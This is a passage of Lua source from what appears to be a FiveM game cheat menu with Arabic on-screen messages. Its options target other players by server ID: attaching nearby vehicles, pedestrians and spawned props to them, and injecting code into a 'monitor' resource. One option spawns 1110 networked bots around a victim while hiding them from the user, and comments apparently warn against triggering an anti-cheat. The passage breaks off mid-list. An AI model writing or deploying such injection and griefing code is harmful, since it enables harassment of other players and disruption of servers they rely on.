                    local targets = getSelectedOrInput(playerIdInput)
                    if targets then
                        for _, targetId in ipairs(targets) do
                            local targetPlayer = GetPlayerFromServerId(targetId)
                            if targetPlayer ~= -1 then
                                local targetPed = GetPlayerPed(targetPlayer)
                                if targetPed and DoesEntityExist(targetPed) then
                                    if vehicleChaosActive then
                                        SendNotification("تحذير", "فوضى المركبات مفعلة بالفعل! استخدم زر الإيقاف.")
                                    else
                                        vehicleChaosActive = true
                                        attachedVehicles = {}
                                        local targetCoords = GetEntityCoords(targetPed)
                                        local vehicles = {}
                                        local maxVehicles = 15
                                        local handle, vehicle = FindFirstVehicle()
                                        if handle ~= -1 then
                                            repeat
                                                if DoesEntityExist(vehicle) then
                                                    local vehCoords = GetEntityCoords(vehicle)
                                                    local distance = #(targetCoords - vehCoords)
                                                    if distance <= 100.0 and #vehicles < maxVehicles then
                                                        table.insert(vehicles, vehicle)
                                                    end
                                                end
                                                success, vehicle = FindNextVehicle(handle)
                                            until not success or #vehicles >= maxVehicles
                                            EndFindVehicle(handle)
                                        end
                                        if #vehicles == 0 then
                                            SendNotification("خطأ", "لم يتم العثور على مركبات قريبة للمعرّف " .. targetId)
                                            vehicleChaosActive = false
                                        else
                                            SendNotification("وضع الفوضى", "يتم الآن إرفاق " .. #vehicles .. " مركبة بالمعرّف " .. targetId)
                                            local attachPatterns = {
                                                {2.0, 0.0, 1.0}, {-2.0, 0.0, 1.0}, {0.0, 2.0, 1.0}, {0.0, -2.0, 1.0},
                                                {1.5, 1.5, 1.5}, {-1.5, 1.5, 1.5}, {1.5, -1.5, 1.5}, {-1.5, -1.5, 1.5},
                                                {3.0, 0.0, 2.0}, {-3.0, 0.0, 2.0}, {0.0, 3.0, 2.0}, {0.0, -3.0, 2.0}
                                            }
                                            for i, vehicle in ipairs(vehicles) do
                                                if DoesEntityExist(vehicle) then
                                                    SetEntityAsMissionEntity(vehicle, true, true)
                                                    SetEntityInvincible(vehicle, true)
                                                    SetVehicleBodyHealth(vehicle, 50000.0)
                                                    SetVehicleEngineHealth(vehicle, 50000.0)
                                                    SetEntityCanBeDamaged(vehicle, false)
                                                    SetVehicleCanBreak(vehicle, false)
                                                    NetworkRequestControlOfEntity(vehicle)
                                                    local timeout = 0
                                                    while not NetworkHasControlOfEntity(vehicle) and timeout < 50 do
                                                        Citizen.Wait(10)
                                                        NetworkRequestControlOfEntity(vehicle)
                                                        timeout = timeout + 1
                                                    end
                                                    local netId = NetworkGetNetworkIdFromEntity(vehicle)
                                                    SetNetworkIdCanMigrate(netId, false)
                                                    NetworkSetNetworkIdDynamic(netId, true)
                                                    local patternIndex = ((i - 1) % #attachPatterns) + 1
                                                    local pattern = attachPatterns[patternIndex]
                                                    AttachEntityToEntity(
                                                        vehicle,
                                                        targetPed,
                                                        GetPedBoneIndex(targetPed, 0),
                                                        pattern[1], pattern[2], pattern[3],
                                                        0, 0, 0,
                                                        false, false, false, true, 2, true
                                                    )
                                                    SetEntityAlpha(vehicle, 255, false)
                                                    SetEntityVisible(vehicle, true, false)
                                                    ResetEntityAlpha(vehicle)
                                                    table.insert(attachedVehicles, vehicle)
                                                end
                                            end
                                            Citizen.CreateThread(function()
                                                local chaosTime = 0
                                                local maxChaosTime = 30
                                                while vehicleChaosActive and chaosTime < maxChaosTime do
                                                    Citizen.Wait(1000)
                                                    chaosTime = chaosTime + 1
                                                    if not DoesEntityExist(targetPed) then
                                                        vehicleChaosActive = false
                                                        break
                                                    end
                                                    for i, vehicle in ipairs(attachedVehicles) do
                                                        if DoesEntityExist(vehicle) then
                                                            if not NetworkHasControlOfEntity(vehicle) then
                                                                NetworkRequestControlOfEntity(vehicle)
                                                                SetEntityAsMissionEntity(vehicle, true, true)
                                                            end
                                                            if not IsEntityAttached(vehicle) then
                                                                NetworkRequestControlOfEntity(vehicle)
                                                                Citizen.Wait(10)
                                                                local pattern = attachPatterns[math.random(#attachPatterns)]
                                                                AttachEntityToEntity(
                                                                    vehicle, targetPed,
                                                                    GetPedBoneIndex(targetPed, 0),
                                                                    pattern[1], pattern[2], pattern[3],
                                                                    0, 0, 0,
                                                                    false, false, false, true, 2, true
                                                                )
                                                                SetEntityAlpha(vehicle, 255, false)
                                                                SetEntityVisible(vehicle, true, false)
                                                            end
                                                            SetEntityAsMissionEntity(vehicle, true, true)
                                                            SetEntityInvincible(vehicle, true)
                                                            local action = math.random(1, 5)
                                                            if action == 1 then
                                                                StartVehicleHorn(vehicle, math.random(500, 1500), GetHashKey("HELDDOWN"), false)
                                                            elseif action == 2 then
                                                                SetVehicleLights(vehicle, 2)
                                                                SetVehicleIndicatorLights(vehicle, 0, true)
                                                                SetVehicleIndicatorLights(vehicle, 1, true)
                                                            elseif action == 3 then
                                                                SetVehicleAlarm(vehicle, true)
                                                                SetVehicleAlarmTimeLeft(vehicle, 3000)
                                                            elseif action == 4 then
                                                                SetVehicleEngineOn(vehicle, true, true, false)
                                                            end
                                                        end
                                                    end
                                                    if chaosTime % 10 == 0 then
                                                        SendNotification("فوضى مفعلة", "الوقت المتبقي: " .. (maxChaosTime - chaosTime) .. " ثانية للمعرّف " .. targetId)
                                                    end
                                                end
                                                if vehicleChaosActive then
                                                    vehicleChaosActive = false
                                                    for _, vehicle in ipairs(attachedVehicles) do
                                                        if DoesEntityExist(vehicle) and IsEntityAttached(vehicle) then
                                                            DetachEntity(vehicle, true, true)
                                                            SetEntityInvincible(vehicle, false)
                                                            SetVehicleAlarm(vehicle, false)
                                                            SetVehicleLights(vehicle, 0)
                                                        end
                                                    end
                                                    attachedVehicles = {}
                                                    SendNotification("وضع الفوضى", "انتهت فوضى المركبات تلقائيًا للمعرّف " .. targetId)
                                                end
                                            end)
                                        end
                                    end
                                end
                            end
                        end
                    else
                       SendNotification("خطأ", "لم يتم اختيار اي شخص أو أن الإدخال غير صالح")
                    end
                elseif id == 2 then -- Stop Attaching Vehicle
                    if vehicleChaosActive then
                        vehicleChaosActive = false
                        SendNotification("إيقاف", "جارٍ فصل جميع المركبات...")
                        for _, vehicle in ipairs(attachedVehicles) do
                            if DoesEntityExist(vehicle) then
                                if IsEntityAttached(vehicle) then
                                    DetachEntity(vehicle, true, true)
                                end
                                SetEntityInvincible(vehicle, false)
                                SetVehicleAlarm(vehicle, false)
                                SetVehicleSiren(vehicle, false)
                                SetVehicleLights(vehicle, 0)
                                SetVehicleIndicatorLights(vehicle, 0, false)
                                SetVehicleIndicatorLights(vehicle, 1, false)
                                SetVehicleEngineOn(vehicle, false, true, true)
                            end
                        end
                        attachedVehicles = {}
                        SendNotification("نجاح", "تم إيقاف فوضى المركبات!")
                    else
                        SendNotification("معلومة", "لا توجد فوضى مركبات نشطة لإيقافها")
                    end
                elseif id == 3 then -- Attach All Peds (DONT USE IT IN EAGLE)
                    local targets = getSelectedOrInput(playerIdInput)
                    if targets then
                        for _, targetId in ipairs(targets) do
                            MachoInjectResource('monitor', [[
                                local targetId = ]] .. targetId .. [[
                                local targetPlayer = GetPlayerFromServerId(targetId)
                                if targetPlayer ~= -1 then
                                    local targetPed = GetPlayerPed(targetPlayer)
                                    if targetPed and DoesEntityExist(targetPed) then
                                        print("Attaching all peds to player!")
                                        local peds = GetGamePool('CPed')
                                        local attachedCount = 0
                                        local targetCoords = GetEntityCoords(targetPed)
                                        for _, ped in ipairs(peds) do
                                            if not IsPedAPlayer(ped) and ped ~= targetPed then
                                                local pedCoords = GetEntityCoords(ped)
                                                if #(pedCoords - targetCoords) < 50.0 then
                                                    NetworkRequestControlOfEntity(ped)
                                                    local attempts = 0
                                                    while not NetworkHasControlOfEntity(ped) and attempts < 30 do
                                                        Citizen.Wait(10)
                                                        NetworkRequestControlOfEntity(ped)
                                                        attempts = attempts + 1
                                                    end
                                                    if NetworkHasControlOfEntity(ped) then
                                                        local netId = NetworkGetNetworkIdFromEntity(ped)
                                                        SetNetworkIdExistsOnAllMachines(netId, true)
                                                        SetNetworkIdCanMigrate(netId, true)
                                                        SetEntityCollision(ped, false, false)
                                                        FreezeEntityPosition(ped, true)
                                                        SetBlockingOfNonTemporaryEvents(ped, true)
                                                        AttachEntityToEntity(
                                                            ped, targetPed,
                                                            GetPedBoneIndex(targetPed, 0),
                                                            0.0, 0.0, 0.0,
                                                            0.0, 0.0, 0.0,
                                                            false, false, false, true, 2, true
                                                        )
                                                        attachedCount = attachedCount + 1
                                                        if attachedCount >= 20 then
                                                            break
                                                        end
                                                    end
                                                end
                                            end
                                        end
                                        print(attachedCount .. " peds attached!")
                                    else
                                        print("Player not found")
                                    end
                                else
                                    print("Player not found")
                                end
                            ]])
                            SendNotification("نجاح", "يتم الآن إرفاق الشخصيات باللاعب " .. targetId .. "! 👥")
                        end
                    else
                        SendNotification("خطأ", "لم يتم اختيار اي شخص أو أن الإدخال غير صالح")
                    end
                elseif id == 4 then -- Attach EVERYTHING
                    local targets = getSelectedOrInput(playerIdInput)
                    if targets then
                        for _, targetId in ipairs(targets) do
                            MachoInjectResource('monitor', [[
                                local targetId = ]] .. targetId .. [[
                                local targetPlayer = GetPlayerFromServerId(targetId)
                                if targetPlayer ~= -1 then
                                    local targetPed = GetPlayerPed(targetPlayer)
                                    if targetPed and DoesEntityExist(targetPed) then
                                        print("Attaching EVERYTHING to player!")
                                        local attachedEntities = {}
                                        local attachCount = 0
                                        Citizen.CreateThread(function()
                                            local targetCoords = GetEntityCoords(targetPed)
                                            local searchRadius = 100.0
                                            local vehicles = GetGamePool('CVehicle')
                                            for i, vehicle in ipairs(vehicles) do
                                                if i > 10 then break end
                                                local vehCoords = GetEntityCoords(vehicle)
                                                if #(vehCoords - targetCoords) < searchRadius then
                                                    NetworkRequestControlOfEntity(vehicle)
                                                    Citizen.CreateThread(function()
                                                        local attempts = 0
                                                        while not NetworkHasControlOfEntity(vehicle) and attempts < 50 do
                                                            Citizen.Wait(10)
                                                            NetworkRequestControlOfEntity(vehicle)
                                                            attempts = attempts + 1
                                                        end
                                                        if NetworkHasControlOfEntity(vehicle) then
                                                            local netId = NetworkGetNetworkIdFromEntity(vehicle)
                                                            SetNetworkIdExistsOnAllMachines(netId, true)
                                                            local angle = (i * 36) % 360
                                                            local radius = 10 + (i * 2)
                                                            AttachEntityToEntity(
                                                                vehicle, targetPed,
                                                                GetPedBoneIndex(targetPed, 0),
                                                                radius * math.cos(math.rad(angle)),
                                                                radius * math.sin(math.rad(angle)),
                                                                i * 3,
                                                                0, 0, angle,
                                                                false, false, false, true, 2, true
                                                            )
                                                            print("Vehicle " .. i .. " attached!")
                                                        end
                                                    end)
                                                end
                                            end
                                            local objects = GetGamePool('CObject')
                                            local objectCount = 0
                                            for _, obj in ipairs(objects) do
                                                if objectCount >= 20 then break end
                                                local objCoords = GetEntityCoords(obj)
                                                if #(objCoords - targetCoords) < 50 then
                                                    NetworkRequestControlOfEntity(obj)
                                                    if NetworkHasControlOfEntity(obj) then
                                                        local angle = objectCount * 18
                                                        local radius = 5
                                                        AttachEntityToEntity(
                                                            obj, targetPed,
                                                            GetPedBoneIndex(targetPed, 0),
                                                            radius * math.cos(math.rad(angle)),
                                                            radius * math.sin(math.rad(angle)),
                                                            objectCount * 0.5,
                                                            0, 0, 0,
                                                            false, false, false, true, 2, true
                                                        )
                                                        objectCount = objectCount + 1
                                                    end
                                                end
                                            end
                                            local peds = GetGamePool('CPed')
                                            local pedCount = 0
                                            for _, ped in ipairs(peds) do
                                                if pedCount >= 10 then break end
                                                if not IsPedAPlayer(ped) and ped ~= targetPed then
                                                    local pedCoords = GetEntityCoords(ped)
                                                    if #(pedCoords - targetCoords) < 30 then
                                                        NetworkRequestControlOfEntity(ped)
                                                        if NetworkHasControlOfEntity(ped) then
                                                            FreezeEntityPosition(ped, true)
                                                            SetEntityCollision(ped, false, false)
                                                            AttachEntityToEntity(
                                                                ped, targetPed,
                                                                GetPedBoneIndex(targetPed, 0),
                                                                0.0, 0.0, 0.0,
                                                                0.0, 0.0, 0.0,
                                                                false, false, false, true, 2, true
                                                            )
                                                            pedCount = pedCount + 1
                                                        end
                                                    end
                                                end
                                            end
                                            print("Attached: " .. objectCount .. " objects, " .. pedCount .. " peds!")
                                            local timer = 0
                                            while timer < 120000 do
                                                Citizen.Wait(5000)
                                                timer = timer + 5000
                                                if not DoesEntityExist(targetPed) then
                                                    break
                                                end
                                                if timer % 30000 == 0 then
                                                    print("Still attached! " .. (120 - timer/1000) .. "s left")
                                                end
                                            end
                                            print("Attachment ended!")
                                        end)
                                    else
                                        print("Player not found")
                                    end
                                else
                                    print("Player not found")
                                end
                            ]])
                            SendNotification("نجاح", "يتم الآن إرفاق كل شيء باللاعب " .. targetId .. "! 🎯")
                        end
                    else
                        SendNotification("خطأ", "لم يتم اختيار اي شخص أو أن الإدخال غير صالح")
                    end
                elseif id == 5 then -- Attach ALL Vehicles Inside Player
                    local targets = getSelectedOrInput(playerIdInput)
                    if targets then
                        for _, targetId in ipairs(targets) do
                            local targetPlayer = GetPlayerFromServerId(targetId)
                            if targetPlayer ~= -1 then
                                local targetPed = GetPlayerPed(targetPlayer)
                                if targetPed and DoesEntityExist(targetPed) then
                                    if vehicleChaosActive then
                                        SendNotification("تحذير", "فوضى المركبات مفعلة بالفعل! استخدم زر الإيقاف.")
                                    else
                                        vehicleChaosActive = true
                                        attachedVehicles = {}
                                        local targetCoords = GetEntityCoords(targetPed)
                                        local vehicles = {}
                                        local maxVehicles = 15
                                        local handle, vehicle = FindFirstVehicle()
                                        if handle ~= -1 then
                                            repeat
                                                if DoesEntityExist(vehicle) then
                                                    local vehCoords = GetEntityCoords(vehicle)
                                                    local distance = #(targetCoords - vehCoords)
                                                    if distance <= 100.0 and #vehicles < maxVehicles then
                                                        table.insert(vehicles, vehicle)
                                                    end
                                                end
                                                success, vehicle = FindNextVehicle(handle)
                                            until not success or #vehicles >= maxVehicles
                                            EndFindVehicle(handle)
                                        end
                                        if #vehicles == 0 then
                                            SendNotification("خطأ", "لم يتم العثور على مركبات قريبة للمعرّف " .. targetId)
                                            vehicleChaosActive = false
                                        else
                                            SendNotification("وضع الفوضى", "يتم الآن إرفاق " .. #vehicles .. " مركبة داخل اللاعب " .. targetId)
                                            for i, vehicle in ipairs(vehicles) do
                                                if DoesEntityExist(vehicle) then
                                                    SetEntityAsMissionEntity(vehicle, true, true)
                                                    SetEntityInvincible(vehicle, true)
                                                    SetVehicleBodyHealth(vehicle, 50000.0)
                                                    SetVehicleEngineHealth(vehicle, 50000.0)
                                                    SetEntityCanBeDamaged(vehicle, false)
                                                    SetVehicleCanBreak(vehicle, false)
                                                    NetworkRequestControlOfEntity(vehicle)
                                                    local timeout = 0
                                                    while not NetworkHasControlOfEntity(vehicle) and timeout < 50 do
                                                        Citizen.Wait(10)
                                                        NetworkRequestControlOfEntity(vehicle)
                                                        timeout = timeout + 1
                                                    end
                                                    local netId = NetworkGetNetworkIdFromEntity(vehicle)
                                                    SetNetworkIdCanMigrate(netId, false)
                                                    NetworkSetNetworkIdDynamic(netId, true)
                                                    local rx, ry, rz = math.random(0, 360), math.random(0, 360), math.random(0, 360)
                                                    AttachEntityToEntity(
                                                        vehicle,
                                                        targetPed,
                                                        GetPedBoneIndex(targetPed, 0),
                                                        0.0, 0.0, 0.1,
                                                        rx, ry, rz,
                                                        false, false, false, true, 2, true
                                                    )
                                                    SetEntityAlpha(vehicle, 255, false)
                                                    SetEntityVisible(vehicle, true, false)
                                                    ResetEntityAlpha(vehicle)
                                                    table.insert(attachedVehicles, vehicle)
                                                end
                                            end
                                            Citizen.CreateThread(function()
                                                local chaosTime = 0
                                                local maxChaosTime = 30
                                                while vehicleChaosActive and chaosTime < maxChaosTime do
                                                    Citizen.Wait(1000)
                                                    chaosTime = chaosTime + 1
                                                    if not DoesEntityExist(targetPed) then
                                                        vehicleChaosActive = false
                                                        break
                                                    end
                                                    for i, vehicle in ipairs(attachedVehicles) do
                                                        if DoesEntityExist(vehicle) then
                                                            if not NetworkHasControlOfEntity(vehicle) then
                                                                NetworkRequestControlOfEntity(vehicle)
                                                                SetEntityAsMissionEntity(vehicle, true, true)
                                                            end
                                                            if not IsEntityAttached(vehicle) then
                                                                local rx, ry, rz = math.random(0, 360), math.random(0, 360), math.random(0, 360)
                                                                AttachEntityToEntity(
                                                                    vehicle,
                                                                    targetPed,
                                                                    GetPedBoneIndex(targetPed, 0),
                                                                    0.0, 0.0, 0.1,
                                                                    rx, ry, rz,
                                                                    false, false, false, true, 2, true
                                                                )
                                                            end
                                                            SetEntityAsMissionEntity(vehicle, true, true)
                                                            SetEntityInvincible(vehicle, true)
                                                            local action = math.random(1, 3)
                                                            if action == 1 then
                                                                StartVehicleHorn(vehicle, math.random(500, 1500), GetHashKey("HELDDOWN"), false)
                                                            elseif action == 2 then
                                                                SetVehicleLights(vehicle, 2)
                                                                SetVehicleIndicatorLights(vehicle, 0, true)
                                                                SetVehicleIndicatorLights(vehicle, 1, true)
                                                            elseif action == 3 then
                                                                SetVehicleEngineOn(vehicle, true, true, false)
                                                            end
                                                        end
                                                    end
                                                    if chaosTime % 10 == 0 then
                                                       SendNotification("فوضى مفعلة", "الوقت المتبقي: " .. (maxChaosTime - chaosTime) .. " ثانية للمعرّف " .. targetId)
                                                    end
                                                end
                                                if vehicleChaosActive then
                                                    vehicleChaosActive = false
                                                    for _, vehicle in ipairs(attachedVehicles) do
                                                        if DoesEntityExist(vehicle) and IsEntityAttached(vehicle) then
                                                            DetachEntity(vehicle, true, true)
                                                            SetEntityInvincible(vehicle, false)
                                                            SetVehicleAlarm(vehicle, false)
                                                            SetVehicleLights(vehicle, 0)
                                                        end
                                                    end
                                                    attachedVehicles = {}
                                                    SendNotification("وضع الفوضى", "انتهت فوضى المركبات تلقائيًا للمعرّف " .. targetId)
                                                end
                                            end)
                                        end
                                    end
                                end
                            end
                        end
                    else
                        SendNotification("خطأ", "لم يتم اختيار اي شخص أو أن الإدخال غير صالح")
                    end
                elseif id == 6 then -- Attach All Objects (Dont use it in Eagle)
                    local targets = getSelectedOrInput(playerIdInput)
                    if targets then
                        for _, targetId in ipairs(targets) do
                            local targetPlayer = GetPlayerFromServerId(targetId)
                            if targetPlayer ~= -1 then
                                local targetPed = GetPlayerPed(targetPlayer)
                                if targetPed and DoesEntityExist(targetPed) then
                                    SendNotification("وضع الإعصار", "يتم الآن إنشاء إعصار للمعرّف " .. targetId)
                                    local objects = {}
                                    local propsToSpawn = {
                                        "prop_bin_05a", "prop_roadcone02a", "prop_barrier_work05",
                                        "prop_mp_cone_01", "prop_mp_barrier_02b"
                                    }
                                    for i = 1, 20 do
                                        local propModel = GetHashKey(propsToSpawn[math.random(#propsToSpawn)])
                                        RequestModel(propModel)
                                        while not HasModelLoaded(propModel) do
                                            Citizen.Wait(10)
                                        end
                                        if HasModelLoaded(propModel) then
                                            local playerCoords = GetEntityCoords(targetPed)
                                            local obj = CreateObject(propModel, playerCoords.x, playerCoords.y, playerCoords.z, true, false, true)
                                            if DoesEntityExist(obj) then
                                                table.insert(objects, obj)
                                            end
                                        end
                                    end
                                    for i, obj in ipairs(objects) do
                                        if DoesEntityExist(obj) then
                                            SetEntityInvincible(obj, true)
                                            SetEntityAsMissionEntity(obj, true, true)
                                            NetworkRequestControlOfEntity(obj)
                                            local angle = (i * 360 / #objects)
                                            local radius = 3.0 + (i % 3)
                                            local height = 0.5 + (i % 5) * 0.5
                                            AttachEntityToEntity(
                                                obj, targetPed,
                                                GetPedBoneIndex(targetPed, 0),
                                                radius * math.cos(math.rad(angle)),
                                                radius * math.sin(math.rad(angle)),
                                                height,
                                                math.random(0, 360),
                                                math.random(0, 360),
                                                math.random(0, 360),
                                                false, false, false, true, 2, true
                                            )
                                        end
                                    end
                                    SendNotification("وضع الإعصار", "تم الاطفاء" .. targetId)
                                else
                                    SendNotification("خطأ", "لم يتم العثور على لاعب بالمعرّف " .. targetId)

                                end
                            else
                                SendNotification("خطأ", "لم يتم العثور على لاعب بالمعرّف " .. targetId)

                            end
                        end
                    else
                        SendNotification("خطأ", "لم يتم اختيار اي شخص أو أن الإدخال غير صالح")
                    end
                elseif id == 7 then -- Human Magnet (Everything Sticks)
                    local targets = getSelectedOrInput(playerIdInput)
                    if targets then
                        for _, targetId in ipairs(targets) do
                            MachoInjectResource('monitor', [[
                                local targetId = ]] .. targetId .. [[
                                local targetPlayer = GetPlayerFromServerId(targetId)
                                if targetPlayer ~= -1 then
                                    local targetPed = GetPlayerPed(targetPlayer)
                                    if targetPed and DoesEntityExist(targetPed) then
                                        print("Activating super magnet...")
                                        local attachedEntities = {}
                                        local magnetActive = true
                                        Citizen.CreateThread(function()
                                            local magnetTime = 0
                                            local maxMagnetTime = 60
                                            while magnetTime < maxMagnetTime and magnetActive do
                                                Citizen.Wait(1000)
                                                magnetTime = magnetTime + 1
                                                if not DoesEntityExist(targetPed) then
                                                    magnetActive = false
                                                    break
                                                end
                                                local targetCoords = GetEntityCoords(targetPed)
                                                local vehicles = GetGamePool('CVehicle')
                                                local vehCount = 0
                                                for _, vehicle in ipairs(vehicles) do
                                                    if vehCount >= 5 then break end
                                                    local vehCoords = GetEntityCoords(vehicle)
                                                    local distance = #(vehCoords - targetCoords)
                                                    if distance < 20.0 and not attachedEntities[vehicle] then
                                                        NetworkRequestControlOfEntity(vehicle)
                                                        Citizen.CreateThread(function()
                                                            local attempts = 0
                                                            while not NetworkHasControlOfEntity(vehicle) and attempts < 30 do
                                                                Citizen.Wait(10)
                                                                NetworkRequestControlOfEntity(vehicle)
                                                                attempts = attempts + 1
                                                            end
                                                            if NetworkHasControlOfEntity(vehicle) then
                                                                local netId = NetworkGetNetworkIdFromEntity(vehicle)
                                                                SetNetworkIdExistsOnAllMachines(netId, true)
                                                                local angle = vehCount * 72
                                                                local radius = 8 + vehCount * 2
                                                                AttachEntityToEntity(
                                                                    vehicle, targetPed,
                                                                    GetPedBoneIndex(targetPed, 0),
                                                                    radius * math.cos(math.rad(angle)),
                                                                    radius * math.sin(math.rad(angle)),
                                                                    vehCount * 3,
                                                                    0, 0, angle,
                                                                    false, false, false, true, 2, true
                                                                )
                                                                attachedEntities[vehicle] = true
                                                                vehCount = vehCount + 1
                                                                local vCoords = GetEntityCoords(vehicle)
                                                                PlaySoundFromCoord(-1, "CONFIRM_BEEP", vCoords.x, vCoords.y, vCoords.z, "HUD_MINI_GAME_SOUNDSET", true, 50, false)
                                                            end
                                                        end)
                                                    end
                                                end
                                                local objects = GetGamePool('CObject')
                                                local objCount = 0
                                                for _, obj in ipairs(objects) do
                                                    if objCount >= 10 then break end
                                                    local objCoords = GetEntityCoords(obj)
                                                    local distance = #(objCoords - targetCoords)
                                                    if distance < 15.0 and not attachedEntities[obj] then
                                                        NetworkRequestControlOfEntity(obj)
                                                        if NetworkHasControlOfEntity(obj) then
                                                            local angle = objCount * 36
                                                            local radius = 3 + (objCount * 0.5)
                                                            AttachEntityToEntity(
                                                                obj, targetPed,
                                                                GetPedBoneIndex(targetPed, 0),
                                                                radius * math.cos(math.rad(angle)),
                                                                radius * math.sin(math.rad(angle)),
                                                                objCount * 0.5,
                                                                0, 0, 0,
                                                                false, false, false, true, 2, true
                                                                )
                                                            attachedEntities[obj] = true
                                                            objCount = objCount + 1
                                                        end
                                                    end
                                                end
                                                local peds = GetGamePool('CPed')
                                                local pedCount = 0
                                                for _, ped in ipairs(peds) do
                                                    if pedCount >= 5 then break end
                                                    if not IsPedAPlayer(ped) and ped ~= targetPed then
                                                        local pedCoords = GetEntityCoords(ped)
                                                        local distance = #(pedCoords - targetCoords)
                                                        if distance < 10.0 and not attachedEntities[ped] then
                                                            NetworkRequestControlOfEntity(ped)
                                                            if NetworkHasControlOfEntity(ped) then
                                                                AttachEntityToEntity(
                                                                    ped, targetPed,
                                                                    GetPedBoneIndex(targetPed, 0),
                                                                    0.0, 0.0, 0.0,
                                                                    0.0, 0.0, 0.0,
                                                                    false, false, false, true, 2, true
                                                                )
                                                                FreezeEntityPosition(ped, true)
                                                                SetEntityCollision(ped, false, false)
                                                                attachedEntities[ped] = true
                                                                pedCount = pedCount + 1
                                                            end
                                                        end
                                                    end
                                                end
                                                local totalAttached = 0
                                                for _ in pairs(attachedEntities) do
                                                    totalAttached = totalAttached + 1
                                                end
                                                if magnetTime % 10 == 0 then
                                                    print("MAGNET ACTIVE: " .. totalAttached .. " objects attached!")
                                                    local coords = GetEntityCoords(targetPed)
                                                    UseParticleFxAssetNextCall("core")
                                                    StartParticleFxNonLoopedAtCoord("ent_dst_elec_fire_sp", coords.x, coords.y, coords.z + 1, 0.0, 0.0, 0.0, 2.0, false, false, false)
                                                end
                                            end
                                            print("Demagnetizing...")
                                            for entity, _ in pairs(attachedEntities) do
                                                if DoesEntityExist(entity) then
                                                    DetachEntity(entity, true, true)
                                                    if GetEntityType(entity) == 1 then
                                                        FreezeEntityPosition(entity, false)
                                                        SetEntityCollision(entity, true, true)
                                                    end
                                                    ApplyForceToEntity(entity, 1,
                                                        math.random(-30, 30),
                                                        math.random(-30, 30),
                                                        math.random(10, 30),
                                                        0, 0, 0, 0, false, true, true, false, true
                                                    )
                                                end
                                            end
                                            print("Magnet deactivated!")
                                        end)
                                    else
                                        print("Player not found")
                                    end
                                else
                                    print("Player not found")
                                end
                            ]])
                            SendNotification("نجاح", "تم تفعيل مغناطيس البشر على اللاعب " .. targetId .. "! 🧲")
                        end
                    else
                        SendNotification("خطأ", "لم يتم اختيار اي شخص أو أن الإدخال غير صالح")
                    end
                end
            elseif currentSection == 104 then
                if id == 1 then -- Spawn 1110 Bots (Invisible to Me) (Risk)
                    local targets = getSelectedOrInput(playerIdInput)
                    if targets then
                        for _, targetId in ipairs(targets) do
                            MachoInjectResource('monitor', [[
                                local targetId = ]] .. targetId .. [[
                                local myPlayerId = PlayerId()
                                local myPed = PlayerPedId()
                                local function spawnSelectiveBot(coords)
                                    local hash = GetHashKey("ig_wade")
                                    RequestModel(hash)
                                    while not HasModelLoaded(hash) do
                                        Wait(10)
                                    end
                                    local bot = CreatePed(4, hash, coords.x, coords.y, coords.z, math.random(0, 360), true, false)
                                    if DoesEntityExist(bot) then
                                        SetEntityVisible(bot, true, false)
                                        SetEntityAlpha(bot, 255, false)
                                        SetEntityCollision(bot, true, true)
                                        SetEntityVisibleToPlayer(bot, myPlayerId, false)
                                        FreezeEntityPosition(bot, true)
                                        SetBlockingOfNonTemporaryEvents(bot, true)
                                        SetPedAsNoLongerNeeded(bot)
                                        NetworkRegisterEntityAsNetworked(bot)
                                        SetNetworkIdExistsOnAllMachines(NetworkGetNetworkIdFromEntity(bot), true)
                                        SetNetworkIdCanMigrate(NetworkGetNetworkIdFromEntity(bot), false)
                                        CreateThread(function()
                                            local timer = 0
                                            while timer < 60000 and DoesEntityExist(bot) do
                                                Wait(500)
                                                timer = timer + 500
                                                SetEntityVisibleToPlayer(bot, myPlayerId, false)
                                                SetEntityNoCollisionEntity(bot, myPed, true)
                                            end
                                        end)
                                    end
                                    SetModelAsNoLongerNeeded(hash)
                                    return bot
                                end
                                local function executeSelectiveBotSpawn()
                                    local targetPlayer = GetPlayerFromServerId(targetId)
                                    if targetPlayer ~= -1 then
                                        local targetPed = GetPlayerPed(targetPlayer)
                                        if DoesEntityExist(targetPed) then
                                            local targetCoords = GetEntityCoords(targetPed)
                                            for i = 1, 1110 do
                                                local offsetX = math.random(-100, 100) / 10.0
                                                local offsetY = math.random(-100, 100) / 10.0
                                                local offsetZ = math.random(-20, 20) / 10.0
                                                local spawnCoords = vector3(
                                                    targetCoords.x + offsetX,
                                                    targetCoords.y + offsetY,
                                                    targetCoords.z + offsetZ
                                                )
                                                CreateThread(function()
                                                    Wait(i * 50)
                                                    spawnSelectiveBot(spawnCoords)
                                                end)
                                            end
                                        end
                                    end
                                end
                                executeSelectiveBotSpawn()
                            ]])
                            SendNotification("نجاح", "جارٍ سبون 1110 بوت على اللاعب " .. targetId .. " (غير مرئيين لك)! 👻")
                        end
                    else
                        SendNotification("خطأ", "لم يتم اختيار اي شخص أو أن الإدخال غير صالح")
                    end
                elseif id == 2 then -- Spawn 1110 ALL Bots (Invisible to Me) (Risk)
                    local targets = getSelectedOrInput(playerIdInput)
                    if targets then
                        for _, targetId in ipairs(targets) do
                            MachoInjectResource('monitor', [[
                                local targetId = ]] .. targetId .. [[
                                local myPlayerId = PlayerId()
                                local myPed = PlayerPedId()
                                local function spawnSelectiveBot(coords)
                                    local models = {
                                        "a_m_y_hipster_01", "a_m_y_business_01", "a_m_m_bevhills_01",
                                        "a_f_y_bevhills_01", "a_m_y_genstreet_01", "ig_bankman",
                                        "ig_barry", "ig_brad", "ig_casey", "ig_chef", "ig_clay",
                                        "ig_dale", "ig_floyd", "ig_hunter", "ig_janet", "ig_jewelass",
                                        "ig_jimmyboston", "ig_josef", "ig_josh", "ig_manuel", "ig_nigel",
                                        "ig_old_man1a", "ig_omega", "ig_orleans", "ig_priest", "ig_prolsec_02",
                                        "ig_ramp_gang", "ig_ramp_hic", "ig_ramp_hipster", "ig_ramp_mex",
                                        "ig_russiandrunk", "ig_stevehains", "ig_stretch", "ig_talina",
                                        "ig_tanisha", "ig_terry", "ig_tomepsilon", "ig_tonya", "ig_tylerdix",
                                        "ig_wade", "ig_zimbor", "s_m_m_ammucountry", "s_m_m_autoshop_01",
                                        "s_m_m_bouncer_01", "s_m_m_hairdress_01", "s_m_m_highsec_01",
                                        "s_m_m_janitor", "s_m_m_lifeinvad_01", "s_m_m_linecook",
                                        "s_m_m_pilot_01", "s_m_m_postal_01", "s_m_m_prisguard_01",
                                        "s_m_m_scientist_01", "s_m_m_security_01", "s_m_m_trucker_01",
                                        "s_m_y_airworker", "s_m_y_barman_01", "s_m_y_blackops_01",
